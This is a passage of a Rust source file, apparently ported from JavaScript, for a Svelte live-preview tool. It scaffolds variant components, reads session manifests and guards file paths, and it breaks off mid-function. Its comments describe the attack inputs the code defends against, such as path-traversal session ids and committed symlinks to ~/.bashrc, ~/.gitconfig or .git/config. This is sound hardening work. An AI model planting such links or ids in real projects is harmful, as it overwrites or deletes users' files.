//! JS: live/svelte-component.mjs. Svelte live-mode component injection:
//! variants are real `.svelte` components under
//! `node_modules/.impeccable-live/<id>/`, scaffolded from the app's own
//! compiler (through `svelte_bridge`), and accept inlines the chosen variant
//! back into the route with CSS reconciled into the component style block.

use crate::accept_css::{
    bake_param_values, collect_all_selectors, collect_unused_selectors, match_data_p_attr,
    normalize_selector, parse_stylesheet, prune_unused_selectors, quoted_lazy, reconcile_css,
    serialize_nodes, split_selector_list, CssNode,
};
use crate::accept_verify::verify_accepted_source;
use crate::paths::safe_session_id;
use crate::svelte_ast::{analyze_svelte_markup, build_props_script_v2, restore_svelte_markup};
use crate::svelte_bridge::{load_svelte_compiler, SharedBridge};
use crate::util::{exists, is_dir, json_pretty, jsp, safe_read, Env};
use crate::wrap_common::leading_ws;
use impeccable_context::links::is_git_name;
use impeccable_core::js::{trim, WS};
use once_cell::sync::Lazy;
use regex::Regex;
use serde_json::{json, Map, Value};
use std::collections::BTreeSet;

pub const SVELTE_COMPONENT_ROOT: &str = "node_modules/.impeccable-live";
pub const LEGACY_SVELTE_COMPONENT_ROOT: &str = ".impeccable/live/previews";
pub const SVELTE_RUNTIME_FILE: &str = "node_modules/.impeccable-live/__runtime.js";
pub const SVELTE_PROBE_FILE: &str = "node_modules/.impeccable-live/__probe.js";

/// JS: `p.split(path.sep).join('/')`
fn fwd(p: &str) -> String {
    jsp::to_posix(p)
}

/// JS: shouldUseSvelteComponentInjection(filePath)
pub fn should_use_svelte_component_injection(file_path: &str, env: &Env) -> bool {
    let flag = env
        .get("IMPECCABLE_LIVE_SVELTE_COMPONENT")
        .map(|s| s.to_lowercase())
        .unwrap_or_default();
    if flag == "0" || flag == "false" || flag == "no" {
        return false;
    }
    jsp::extname(file_path).to_lowercase() == ".svelte"
}

/// Where an id that is not a safe session id is sent: inside the root, and not itself a valid id, so it collides
/// with no real session.
const INVALID_SESSION_DIR: &str = "invalid.session-id";

/// JS: componentSessionDir(id, cwd). An id that is not a safe session id never becomes a path (impeccable#46):
/// `jsp::join` resolves `..` and clamps only at `/`, so `../../../tmp/victim` named any directory on disk. It maps to
/// one fixed directory inside the root, and the manifest reader and the remover below refuse it outright.
pub fn component_session_dir(id: &str, cwd: &str) -> String {
    let id = safe_session_id(id).unwrap_or(INVALID_SESSION_DIR);
    jsp::join(&[cwd, SVELTE_COMPONENT_ROOT, id])
}

/// impeccable#85: whether a session root (`SVELTE_COMPONENT_ROOT` or `LEGACY_SVELTE_COMPONENT_ROOT`) is a real
/// directory under the project: no component from `cwd` down to it is a link (or anything but a directory), as far
/// as they exist; the rest a `create_dir_all` makes real. A checkout can commit `node_modules/.impeccable-live -> ~`,
/// or the link on `node_modules`, `.impeccable` or `.impeccable/live`, and the startup sweep then removed every
/// directory it listed there. Resolving the link is not enough: one that stays in the project (`-> ../apps`, with a
/// committed manifest in `apps/web`) still had the sweep remove the user's untracked files there. With no link, the
/// root itself is the tool's own directory. The sweep, the removers, the manifest lookup and the wrap and insert
/// entry points ask this first. It says nothing about what is inside the root (see the session-directory follow-up).
pub fn session_root_inside(cwd: &str, root_rel: &str) -> bool {
    let mut at = std::path::PathBuf::from(cwd);
    for part in std::path::Path::new(root_rel).components() {
        at.push(part);
        match std::fs::symlink_metadata(&at) {
            Ok(m) if m.file_type().is_dir() => {}
            Ok(_) => return false,
            Err(e) => return e.kind() == std::io::ErrorKind::NotFound,
        }
    }
    true
}

/// JS: manifestPathForSession(id, cwd)
pub fn manifest_path_for_session(id: &str, cwd: &str) -> String {
    jsp::join(&[&component_session_dir(id, cwd), "manifest.json"])
}

/// JS: ensureRuntimeHelper(cwd)
pub fn ensure_runtime_helper(cwd: &str) -> String {
    let file = jsp::join(&[cwd, SVELTE_RUNTIME_FILE]);
    if let Some(parent) = std::path::Path::new(&file).parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    // impeccable#85: created, never written through. A committed `__runtime.js -> ~/.gitconfig` whose target is
    // absent does not `exist`, and a plain write created the target.
    let _ = write_new(&file, "export { mount, unmount } from 'svelte';\n");
    let probe = jsp::join(&[cwd, SVELTE_PROBE_FILE]);
    let _ = write_new(&probe, "export const impeccableLivePreviewProbe = true;\n");
    file
}

/// Creates `path` with `text`, or does nothing if anything is there: a file, a directory, or a link, dangling or not.
fn write_new(path: &str, text: &str) -> std::io::Result<()> {
    use std::io::Write;
    std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(path)?
        .write_all(text.as_bytes())
}

/// impeccable#87: writes a session file, unless what is there is not a regular file. A checkout can commit a real
/// session directory (its journals make the id active) holding `manifest.json -> ~/.bashrc`.
fn write_no_follow(path: &str, text: &str) -> std::io::Result<()> {
    if std::fs::symlink_metadata(path).is_ok_and(|m| !m.file_type().is_file()) {
        return Err(std::io::Error::other("not a regular file"));
    }
    std::fs::write(path, text)
}

/// impeccable#87 r1: unlinks every entry of a session directory that is neither a regular file nor a directory. The
/// tool never writes through such a link, but the scaffold then tells the agent to edit `v1.svelte` and to write
/// `params.json` in place, and the agent's own write followed a committed `v1.svelte -> ~/.bashrc`. Removing a link
/// never touches its target.
/// r2: it does nothing unless `dir` is itself a real directory (its callers also run `session_dir_inside`), and it
/// works on each entry's own `OsString` path, so a non-UTF-8 name neither escapes it nor stands in for another.
fn clear_session_links(dir: &str) {
    if !std::fs::symlink_metadata(dir).is_ok_and(|m| m.file_type().is_dir()) {
        return;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        let keep = entry
            .file_type()
            .is_ok_and(|t| !t.is_symlink() && (t.is_file() || t.is_dir()));
        if !keep {
            let _ = std::fs::remove_file(entry.path());
        }
    }
}

/// impeccable#87: `session_root_inside` for a session's own directory, `<root>/<id>`: a committed
/// `node_modules/.impeccable-live/web -> ~` is a link under a real root.
pub fn session_dir_inside(cwd: &str, id: &str) -> bool {
    let id = safe_session_id(id).unwrap_or(INVALID_SESSION_DIR);
    session_root_inside(cwd, &format!("{}/{}", SVELTE_COMPONENT_ROOT, id))
}

/// impeccable#91: the part of `url`, a module the browser reported and a journal repeats, from session `id`'s directory
/// on, or None if it is not in there. What stands before it can be any text. The browser reports a manifest it could
/// not read by its bare path, `node_modules/.impeccable-live/<id>/...`.
pub fn session_module_path<'a>(url: &'a str, id: &str) -> Option<&'a str> {
    let find = |root: &str| url.find(&format!("{}/{}/", root, id));
    let at = find(SVELTE_COMPONENT_ROOT).or_else(|| find(LEGACY_SVELTE_COMPONENT_ROOT))?;
    let (before, path) = url.split_at(at);
    let plain = |b: u8| b.is_ascii_alphanumeric() || b"/._-?=&".contains(&b);
    ((before.is_empty() || before.ends_with('/')) && !path.contains("..") && path.bytes().all(plain))
        .then_some(path)
}

static SCRIPT_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"(?is)^(.*?)<script(?-u:\b)[^>]*>.*?</script>").unwrap());
static STYLE_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(&format!(r"(?is)<style(?-u:\b)[^>]*>.*?</style{}*>", WS)).unwrap());
static STYLE_CAP_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(&format!(r"(?is)<style(?-u:\b)[^>]*>(.*?)</style{}*>", WS)).unwrap());
static STYLE_OPEN_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(?i)^<style(?-u:\b)[^>]*>").unwrap());
static STYLE_CLOSE_END_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(&format!(r"(?i)</style{}*>$", WS)).unwrap());

/// JS: parseSvelteComponentFile(content) → (markup, cssLines)
pub fn parse_svelte_component_file(content: &str) -> (String, Vec<String>) {
    let without_script = match SCRIPT_RE.find(content) {
        Some(m) => &content[m.end()..],
        None => content,
    };
    let (markup, style_block) = match STYLE_RE.find(without_script) {
        Some(m) => (
            trim(&without_script[..m.start()]).to_string(),
            m.as_str().to_string(),
        ),
        None => (trim(without_script).to_string(), String::new()),
    };
    let mut css_lines: Vec<String> = if style_block.is_empty() {
        Vec::new()
    } else {
        let a = STYLE_OPEN_RE.replace(&style_block, "");
        let b = STYLE_CLOSE_END_RE.replace(&a, "");
        b.split('\n').map(|l| trim_end_js(l).to_string()).collect()
    };
    while css_lines
        .first()
        .map(|l| trim(l).is_empty())
        .unwrap_or(false)
    {
        css_lines.remove(0);
    }
    while css_lines
        .last()
        .map(|l| trim(l).is_empty())
        .unwrap_or(false)
    {
        css_lines.pop();
    }
    (markup, css_lines)
}

fn trim_end_js(s: &str) -> &str {
    s.trim_end_matches(impeccable_core::js::is_js_whitespace)
}

/// JS: buildInsertVariantStub(variantNum)
fn build_insert_variant_stub(n: i64) -> String {
    format!(
        "{}<div class=\"impeccable-insert-preview\">Insert variant {}</div>\n\n<style>\n  .impeccable-insert-preview {{ display: block; }}\n</style>\n",
        build_props_script_v2(&[]),
        n
    )
}

/// JS: buildVariantStubV2(variantNum, markupWithProps, contract, seededCss)
fn build_variant_stub_v2(
    n: i64,
    markup_with_props: &str,
    contract: &[Value],
    seeded_css: &str,
) -> String {
    let props_comment = if contract.is_empty() {
        String::new()
    } else {
        let parts: Vec<String> = contract
            .iter()
            .map(|c| {
                format!(
                    "{} ({}) <- {{{}}}",
                    c.get("prop")
                        .and_then(|v| v.as_str())
                        .unwrap_or("undefined"),
                    c.get("kind")
                        .and_then(|v| v.as_str())
                        .unwrap_or("undefined"),
                    c.get("expr")
                        .and_then(|v| v.as_str())
                        .unwrap_or("undefined")
                )
            })
            .collect();
        format!("\n<!-- Props: {} -->\n", parts.join(", "))
    };
    let css = if !seeded_css.is_empty() {
        let indented = seeded_css
            .split('\n')
            .map(|l| {
                if trim(l).is_empty() {
                    String::new()
                } else {
                    format!("  {}", l)
                }
            })
            .collect::<Vec<_>>()
            .join("\n");
        format!(
            "\n<style>\n  /* Variant {}: seeded from the route's current rules; restyle or delete freely.\n     ALL rules go inside THIS block. Svelte allows exactly one top-level style\n     element per component; appending a second one is a compile error. */\n{}\n</style>\n",
            n, indented
        )
    } else {
        format!(
            "\n<style>\n  /* Variant {}: add all CSS inside THIS block. Svelte allows exactly\n     one top-level style element; a second one is a compile error. */\n</style>\n",
            n
        )
    };
    format!(
        "{}{}{}\n{}",
        build_props_script_v2(contract),
        props_comment,
        trim(markup_with_props),
        css
    )
}

/// The scaffold outcome.
pub enum Scaffold {
    /// `{ fallback: 'source-preview', reason }`
    Fallback(String),
    Session(ScaffoldedSession),
}

pub struct ScaffoldedSession {
    pub manifest: Value,
    pub manifest_file: String,
    pub component_dir: String,
    pub prop_contract: Vec<Value>,
    pub stub_markup: String,
}

fn manifest_tail(cwd: &str, dir: &str) -> Vec<(&'static str, Value)> {
    vec![
        (
            "componentDir",
            Value::String(fwd(&jsp::relative("/", cwd, dir))),
        ),
        ("componentDirAbs", Value::String(fwd(dir))),
        (
            "runtimeModule",
            Value::String(format!("/{}", SVELTE_RUNTIME_FILE)),
        ),
        (
            "runtimeModuleAbs",
            Value::String(fwd(&jsp::join(&[cwd, SVELTE_RUNTIME_FILE]))),
        ),
        (
            "probeModule",
            Value::String(format!("/{}", SVELTE_PROBE_FILE)),
        ),
        (
            "probeModuleAbs",
            Value::String(fwd(&jsp::join(&[cwd, SVELTE_PROBE_FILE]))),
        ),
    ]
}

/// JS: scaffoldSvelteComponentSession({...})
pub fn scaffold_svelte_component_session(
    id: &str,
    count: i64,
    source_file: &str,
    source_start_line: i64,
    source_end_line: i64,
    original_lines: &[String],
    cwd: &str,
) -> Scaffold {
    if !session_dir_inside(cwd, id) {
        return Scaffold::Fallback(format!(
            "{} or its session directory is a link or not a directory (component previews need real ones in the project)",
            SVELTE_COMPONENT_ROOT
        ));
    }
    let original_markup = original_lines.join("\n");
    let Some(bridge) = load_svelte_compiler(cwd) else {
        return Scaffold::Fallback(
            "svelte 5 compiler not resolvable from the app root".to_string(),
        );
    };
    let analysis = {
        let mut guard = bridge.lock().unwrap();
        let mut parse = |src: &str| guard.parse(src);
        analyze_svelte_markup(&original_markup, &mut parse)
    };
    let analysis = match analysis {
        Ok(a) => a,
        Err(reason) => return Scaffold::Fallback(reason),
    };

    ensure_runtime_helper(cwd);
    let dir = component_session_dir(id, cwd);
    let _ = std::fs::create_dir_all(&dir);
    clear_session_links(&dir);

    let contract = analysis.contract;
    let route_source = safe_read(&jsp::resolve(cwd, &[source_file])).unwrap_or_default();
    let (seeded_css, supersedable) = extract_matching_source_css(&route_source, &original_markup);
    let seeded_selectors: Vec<Value> = supersedable.into_iter().map(Value::String).collect();

    let mut manifest = Map::new();
    manifest.insert("id".into(), Value::String(id.to_string()));
    manifest.insert(
        "previewMode".into(),
        Value::String("svelte-component".into()),
    );
    manifest.insert("contractVersion".into(), json!(2));
    manifest.insert("sourceFile".into(), Value::String(fwd(source_file)));
    manifest.insert("sourceStartLine".into(), json!(source_start_line));
    manifest.insert("sourceEndLine".into(), json!(source_end_line));
    manifest.insert("count".into(), count_value(count));
    manifest.insert("propContract".into(), Value::Array(contract.clone()));
    manifest.insert(
        "originalMarkup".into(),
        Value::String(original_markup.clone()),
    );
    manifest.insert("seededSelectors".into(), Value::Array(seeded_selectors));
    for (k, v) in manifest_tail(cwd, &dir) {
        manifest.insert(k.into(), v);
    }
    let manifest = Value::Object(manifest);
    let _ = write_no_follow(
        &jsp::join(&[&dir, "manifest.json"]),
        &format!("{}\n", json_pretty(&manifest)),
    );

    let mut n = 1;
    while n <= count {
        let variant_file = jsp::join(&[&dir, &format!("v{}.svelte", n)]);
        let _ = write_new(
            &variant_file,
            &build_variant_stub_v2(n, &analysis.markup_with_props, &contract, &seeded_css),
        );
        n += 1;
    }

    let component_dir = manifest
        .get("componentDir")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_string();
    Scaffold::Session(ScaffoldedSession {
        manifest_file: fwd(&jsp::relative(
            "/",
            cwd,
            &jsp::join(&[&dir, "manifest.json"]),
        )),
        component_dir,
        prop_contract: contract,
        stub_markup: analysis.markup_with_props,
        manifest,
    })
}

/// `count` as JSON: NaN (the `i64::MIN` sentinel from `parse_count`) is
/// `null` in JSON.stringify.
fn count_value(count: i64) -> Value {
    if count == i64::MIN {
        Value::Null
    } else {
        json!(count)
    }
}

/// `class\s*=\s*(["'])(.*?)\1` (global): every quoted class attribute value.
pub fn class_attr_values(text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    let needle: Vec<char> = "class".chars().collect();
    let mut out = Vec::new();
    let mut i = 0;
    while i + needle.len() <= chars.len() {
        if chars[i..i + needle.len()] == needle[..] {
            let mut j = i + needle.len();
            while j < chars.len() && impeccable_core::js::is_js_whitespace(chars[j]) {
                j += 1;
            }
            if j < chars.len() && chars[j] == '=' {
                j += 1;
                while j < chars.len() && impeccable_core::js::is_js_whitespace(chars[j]) {
                    j += 1;
                }
                if let Some((content, end)) = quoted_lazy(&chars, j, &|_, _| true) {
                    out.push(content);
                    i = end;
                    continue;
                }
            }
        }
        i += 1;
    }
    out
}

fn split_ws(s: &str) -> Vec<String> {
    s.split(impeccable_core::js::is_js_whitespace)
        .filter(|c| !c.is_empty())
        .map(String::from)
        .collect()
}

static TAG_NAME_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(?i)<([a-z][a-z0-9-]*)").unwrap());

fn is_selector_word_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_' || c == '-'
}

/// `\.<cls>(?![A-Za-z0-9_-])`
fn class_token_in(selector: &str, cls: &str) -> bool {
    let chars: Vec<char> = selector.chars().collect();
    let needle: Vec<char> = format!(".{}", cls).chars().collect();
    let mut i = 0;
    while i + needle.len() <= chars.len() {
        if chars[i..i + needle.len()] == needle[..] {
            let after = i + needle.len();
            if after >= chars.len() || !is_selector_word_char(chars[after]) {
                return true;
            }
        }
        i += 1;
    }
    false
}

/// `(^|[\s>+~,(])<tag>(?![A-Za-z0-9_-])` case-insensitive
fn tag_token_in(selector: &str, tag: &str) -> bool {
    let chars: Vec<char> = selector.to_lowercase().chars().collect();
    let needle: Vec<char> = tag.to_lowercase().chars().collect();
    let mut i = 0;
    while i + needle.len() <= chars.len() {
        if chars[i..i + needle.len()] == needle[..] {
            let before_ok = i == 0 || {
                let b = chars[i - 1];
                impeccable_core::js::is_js_whitespace(b) || matches!(b, '>' | '+' | '~' | ',' | '(')
            };
            let after = i + needle.len();
            let after_ok = after >= chars.len() || !is_selector_word_char(chars[after]);
            if before_ok && after_ok {
                return true;
            }
        }
        i += 1;
    }
    false
}

/// JS: extractMatchingSourceCss(routeSource, originalMarkup) → (css, supersedable)
pub fn extract_matching_source_css(
    route_source: &str,
    original_markup: &str,
) -> (String, Vec<String>) {
    let Some(caps) = STYLE_CAP_RE.captures(route_source) else {
        return (String::new(), Vec::new());
    };
    let mut class_names: Vec<String> = Vec::new();
    for value in class_attr_values(original_markup) {
        for cls in split_ws(&value) {
            if !cls.contains('{') && !class_names.contains(&cls) {
                class_names.push(cls);
            }
        }
    }
    let mut tags: Vec<String> = Vec::new();
    for m in TAG_NAME_RE.captures_iter(original_markup) {
        let t = m[1].to_lowercase();
        if !tags.contains(&t) {
            tags.push(t);
        }
    }
    if class_names.is_empty() && tags.is_empty() {
        return (String::new(), Vec::new());
    }
    let mut supersedable: Vec<String> = Vec::new();
    let mut rule_matches = |prelude: &str| -> bool {
        let mut matched = false;
        for selector in split_selector_list(prelude) {
            if class_names.iter().any(|c| class_token_in(&selector, c)) {
                matched = true;
                let n = normalize_selector(&selector);
                if !supersedable.contains(&n) {
                    supersedable.push(n);
                }
            } else if tags.iter().any(|t| tag_token_in(&selector, t)) {
                matched = true;
            }
        }
        matched
    };
    fn pick(nodes: &[CssNode], rule_matches: &mut dyn FnMut(&str) -> bool) -> Vec<CssNode> {
        let mut kept = Vec::new();
        for node in nodes {
            match node {
                CssNode::Rule { prelude, .. } => {
                    if rule_matches(prelude) {
                        kept.push(node.clone());
                    }
                }
                CssNode::At {
                    children: Some(children),
                    name,
                    prelude,
                    statement,
                    ..
                } => {
                    let kids = pick(children, rule_matches);
                    if !kids.is_empty() {
                        kept.push(CssNode::At {
                            name: name.clone(),
                            prelude: prelude.clone(),
                            children: Some(kids),
                            body: None,
                            statement: *statement,
                        });
                    }
                }
                _ => {}
            }
        }
        kept
    }
    let picked = pick(&parse_stylesheet(&caps[1]), &mut rule_matches);
    (serialize_nodes(&picked, ""), supersedable)
}

/// JS: scaffoldSvelteComponentInsertSession({...})
// Positional parameters kept; an options struct would only rename the same inputs.
#[allow(clippy::too_many_arguments)]
pub fn scaffold_svelte_component_insert_session(
    id: &str,
    count: i64,
    source_file: &str,
    insert_line: i64,
    position: &str,
    anchor_start_line: i64,
    anchor_end_line: i64,
    anchor_lines: &[String],
    cwd: &str,
) -> ScaffoldedSession {
    ensure_runtime_helper(cwd);
    let dir = component_session_dir(id, cwd);
    let _ = std::fs::create_dir_all(&dir);
    clear_session_links(&dir);
    let anchor_markup = anchor_lines.join("\n");
    let mut manifest = Map::new();
    manifest.insert("id".into(), Value::String(id.to_string()));
    manifest.insert("mode".into(), Value::String("insert".into()));
    manifest.insert(
        "previewMode".into(),
        Value::String("svelte-component".into()),
    );
    manifest.insert("sourceFile".into(), Value::String(fwd(source_file)));
    manifest.insert("insertLine".into(), json!(insert_line));
    manifest.insert("position".into(), Value::String(position.to_string()));
    manifest.insert("anchorStartLine".into(), json!(anchor_start_line));
    manifest.insert("anchorEndLine".into(), json!(anchor_end_line));
    manifest.insert(
        "originalMarkup".into(),
        Value::String(anchor_markup.clone()),
    );
    manifest.insert("anchorMarkup".into(), Value::String(anchor_markup));
    manifest.insert("count".into(), count_value(count));
    manifest.insert("propContract".into(), Value::Array(vec![]));
    for (k, v) in manifest_tail(cwd, &dir) {
        manifest.insert(k.into(), v);
    }
    let manifest = Value::Object(manifest);
    let _ = write_no_follow(
        &jsp::join(&[&dir, "manifest.json"]),
        &format!("{}\n", json_pretty(&manifest)),
    );
    let mut n = 1;
    while n <= count {
        let variant_file = jsp::join(&[&dir, &format!("v{}.svelte", n)]);
        let _ = write_new(&variant_file, &build_insert_variant_stub(n));
        n += 1;
    }
    let component_dir = manifest
        .get("componentDir")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_string();
    ScaffoldedSession {
        manifest_file: fwd(&jsp::relative(
            "/",
            cwd,
            &jsp::join(&[&dir, "manifest.json"]),
        )),
        component_dir,
        prop_contract: Vec::new(),
        stub_markup: String::new(),
        manifest,
    }
}

/// JS: readManifest(manifestPath) → `{...data, manifestPath}` (Err on
/// unreadable / unparsable, which the JS threw).
pub fn read_manifest(manifest_path: &str) -> Result<Map<String, Value>, String> {
    let text = safe_read(manifest_path).ok_or_else(|| format!("ENOENT: {}", manifest_path))?;
    let data: Value = serde_json::from_str(&text).map_err(|e| e.to_string())?;
    let mut map = match data {
        Value::Object(o) => o,
        _ => Map::new(),
    };
    map.insert(
        "manifestPath".into(),
        Value::String(manifest_path.to_string()),
    );
    Ok(map)
}

/// JS: findSvelteComponentManifest(id, cwd). `Err` when the direct manifest
/// exists but does not parse (the JS threw out of readManifest there).
pub fn find_svelte_component_manifest(
    id: &str,
    cwd: &str,
) -> Result<Option<Map<String, Value>>, String> {
    // impeccable#46: an unsafe id names no session, and a manifest is the session's only if its own id matches, on
    // the direct and legacy paths as in the scan below. The accept path removes the session dir by that id.
    if safe_session_id(id).is_err() {
        return Ok(None);
    }
    let owns = |m: &Map<String, Value>| m.get("id").and_then(|v| v.as_str()) == Some(id);
    let direct = manifest_path_for_session(id, cwd);
    if session_dir_inside(cwd, id) && exists(&direct) {
        let m = read_manifest(&direct)?;
        if owns(&m) {
            return Ok(Some(m));
        }
    }
    let legacy = jsp::join(&[cwd, LEGACY_SVELTE_COMPONENT_ROOT, id, "manifest.json"]);
    if session_root_inside(cwd, &format!("{}/{}", LEGACY_SVELTE_COMPONENT_ROOT, id))
        && exists(&legacy)
    {
        let m = read_manifest(&legacy)?;
        if owns(&m) {
            return Ok(Some(m));
        }
    }
    for root_rel in [SVELTE_COMPONENT_ROOT, LEGACY_SVELTE_COMPONENT_ROOT] {
        let root = jsp::join(&[cwd, root_rel]);
        if !exists(&root) || !session_root_inside(cwd, root_rel) {
            continue;
        }
        let Some(entries) = crate::source_search::read_dir_sorted(&root) else {
            continue;
        };
        for entry in entries {
            if !entry.is_dir {
                continue;
            }
            let candidate = jsp::join(&[&root, &entry.name, "manifest.json"]);
            if !exists(&candidate) {
                continue;
            }
            if let Ok(m) = read_manifest(&candidate) {
                if m.get("id").and_then(|v| v.as_str()) == Some(id) {
                    return Ok(Some(m));
                }
            }
        }
    }
    Ok(None)
}

/// `full` with its links followed, if that is a path inside the project and not under `.git/`; else what is wrong.
fn real_in_project(full: &str, cwd: &str) -> Result<std::path::PathBuf, &'static str> {
    let (Ok(root), Ok(real)) = (std::fs::canonicalize(cwd), std::fs::canonicalize(full)) else {
        return Err("escapes project root");
    };
    match real.strip_prefix(&root) {
        Ok(r) if !r.as_os_str().is_empty() => {
            if r.components()
                .any(|c| matches!(c, std::path::Component::Normal(n) if is_git_name(n)))
            {
                return Err("is under .git/");
            }
        }
        _ => return Err("escapes project root"),
    }
    Ok(real)
}

/// Whether `live-wrap` or `live-insert` must refuse `--file` (impeccable#45): both read that file into their answer and
/// write to it, so it is held to the project as the `/source` route is, absolute or not. A file that is not there is
/// judged by its text, and the verb then reports it missing.
pub fn file_leaves_project(file: &str, cwd: &str) -> bool {
    let full = jsp::resolve(cwd, &[file]);
    if exists(&full) {
        return real_in_project(&full, cwd).is_err();
    }
    let rel = jsp::relative("/", cwd, &full);
    rel == ".." || rel.starts_with("../") || jsp::is_absolute(&rel)
}

/// JS: resolveSourceFile(sourceFile, cwd) → abs path or the thrown message.
pub fn resolve_source_file(source_file: Option<&str>, cwd: &str) -> Result<String, String> {
    let Some(sf) = source_file.filter(|s| !s.is_empty()) else {
        return Err("Invalid svelte-component source file".to_string());
    };
    if jsp::is_absolute(sf) {
        return Err("Invalid svelte-component source file".to_string());
    }
    let full = jsp::resolve(cwd, &[sf]);
    let rel = jsp::relative("/", cwd, &full);
    if rel.is_empty() || rel.starts_with("..") || jsp::is_absolute(&rel) {
        return Err("Svelte-component source file escapes project root".to_string());
    }
    if !exists(&full) {
        return Err(format!("Svelte-component source file not found: {}", sf));
    }
    // impeccable#47: the accept writes this file, and the check above is text. A committed `src/page.svelte ->
    // ~/.bashrc` passed it, and the write followed the link out of the project. Resolved on both sides, as the
    // `/source` route does (#618), the file must still be inside the project, and not under `.git/` (a committed
    // `src/page.svelte -> ../.git/config`), which a checkout cannot commit and the auditLog rule (#81) also refuses.
    // The resolved path is what is returned, so the read and the write go to the file that was checked.
    real_in_project(&full, cwd)
        .map_err(|why| format!("Svelte-component source file {}", why))?
        .into_os_string()
        .into_string()
        .map_err(|_| "Invalid svelte-component source file".to_string())
}

/// impeccable#91: whether a file a journal names, relative or absolute, is one in the project.
pub fn in_project(file: &str, cwd: &str) -> bool {
    let rel = if jsp::is_absolute(file) {
        jsp::relative("/", cwd, file)
    } else {
        file.to_string()
    };
    resolve_source_file(Some(&rel), cwd).is_ok()
}

/// impeccable#47: the directory a session's variants and `params.json` are read from: the one its manifest was
/// found in (`read_manifest` sets `manifestPath`; since #46 that is under a session root, with a matching id). Not
/// the manifest's own `componentDir`, which is a field like any other and once named any directory on disk.
fn session_dir_of(manifest: &Map<String, Value>) -> Option<String> {
    manifest
        .get("manifestPath")
        .and_then(|v| v.as_str())
        .map(jsp::dirname)
}

/// A session file the accept reads, if it is a regular file: a variant or `params.json` that is a symlink is not
/// one this tool wrote, and its target would be spliced into the source.
pub(crate) fn read_session_file(path: &str) -> Option<String> {
    let regular = std::fs::symlink_metadata(path).is_ok_and(|m| m.file_type().is_file());
    if regular {
        safe_read(path)
    } else {
        None
    }
}

// ---------------------------------------------------------------------------
// Accept-time CSS sanitizing (defensive path for off-spec variants)
// ---------------------------------------------------------------------------

struct RawRule {
    prelude: String,
    body: String,
}

/// JS: parseCssRules(css)
fn parse_css_rules(css: &str) -> Vec<RawRule> {
    let text: Vec<char> = css.chars().collect();
    let mut rules = Vec::new();
    let mut i = 0;
    while i < text.len() {
        while i < text.len() && impeccable_core::js::is_js_whitespace(text[i]) {
            i += 1;
        }
        let prelude_start = i;
        while i < text.len() && text[i] != '{' {
            i += 1;
        }
        if i >= text.len() {
            break;
        }
        let prelude = trim(&text[prelude_start..i].iter().collect::<String>()).to_string();
        i += 1;
        let body_start = i;
        let mut depth = 1;
        let mut quote: Option<char> = None;
        let mut comment = false;
        while i < text.len() && depth > 0 {
            let ch = text[i];
            let next = text.get(i + 1).copied();
            if comment {
                if ch == '*' && next == Some('/') {
                    comment = false;
                    i += 2;
                    continue;
                }
                i += 1;
                continue;
            }
            if let Some(q) = quote {
                if ch == '\\' {
                    i += 2;
                    continue;
                }
                if ch == q {
                    quote = None;
                }
                i += 1;
                continue;
            }
            if ch == '/' && next == Some('*') {
                comment = true;
                i += 2;
                continue;
            }
            if ch == '"' || ch == '\'' {
                quote = Some(ch);
                i += 1;
                continue;
            }
            if ch == '{' {
                depth += 1;
            } else if ch == '}' {
                depth -= 1;
            }
            i += 1;
        }
        let end = i.saturating_sub(1).max(body_start).min(text.len());
        let body: String = text[body_start..end].iter().collect();
        if !prelude.is_empty() {
            rules.push(RawRule { prelude, body });
        }
    }
    rules
}

static READY_DECL_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(&format!(r"--impeccable-variant-ready{}*:", WS)).unwrap());
static SCOPE_PRELUDE_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(?i)^@scope(?-u:\b)").unwrap());
static SCOPE_CHILD_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(&format!(r":scope(?:\[[^\]]+\])?{ws}*>{ws}*", ws = WS)).unwrap());
static SCOPE_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r":scope(?:\[[^\]]+\])?").unwrap());
static WS_RUN_RE: Lazy<Regex> = Lazy::new(|| Regex::new(&format!("{}+", WS)).unwrap());
static LEADING_COMB_RE: Lazy<Regex> = Lazy::new(|| Regex::new(&format!(r"^[>+~]{}*", WS)).unwrap());

/// Remove `[data-impeccable-variant=<q>...<q>]` occurrences; `only` restricts
/// to a specific value.
fn strip_variant_attrs(selector: &str, only: Option<&str>) -> (String, bool) {
    let chars: Vec<char> = selector.chars().collect();
    let prefix: Vec<char> = "[data-impeccable-variant=".chars().collect();
    let mut out = String::new();
    let mut found = false;
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '['
            && i + prefix.len() <= chars.len()
            && chars[i..i + prefix.len()] == prefix[..]
        {
            let at = i + prefix.len();
            if let Some((content, end)) = quoted_lazy(&chars, at, &|t, j| t.get(j) == Some(&']')) {
                let ok = match only {
                    Some(v) => content == v,
                    None => true,
                };
                if ok {
                    found = true;
                    i = end + 1;
                    continue;
                }
            }
        }
        out.push(chars[i]);
        i += 1;
    }
    (out, found)
}

fn selector_has_variant(selector: &str, variant_num: &str) -> bool {
    strip_variant_attrs(selector, Some(variant_num)).1
}

fn rewrite_param_selectors(
    selector: &str,
    param_values: Option<&Map<String, Value>>,
) -> (bool, String) {
    let chars: Vec<char> = selector.chars().collect();
    let mut keep = true;
    let mut out = String::new();
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '[' {
            if let Some((end, key, expected)) = match_data_p_attr(&chars, i, None) {
                match param_values.and_then(|pv| pv.get(&key)) {
                    None => {}
                    Some(actual) => match expected {
                        Some(e) => {
                            if crate::accept_css::js_string(actual) != e {
                                keep = false;
                            }
                        }
                        None => {
                            let off = match actual {
                                Value::Bool(false) | Value::Null => true,
                                Value::String(s) => s == "false" || s == "off" || s == "0",
                                _ => false,
                            };
                            if off {
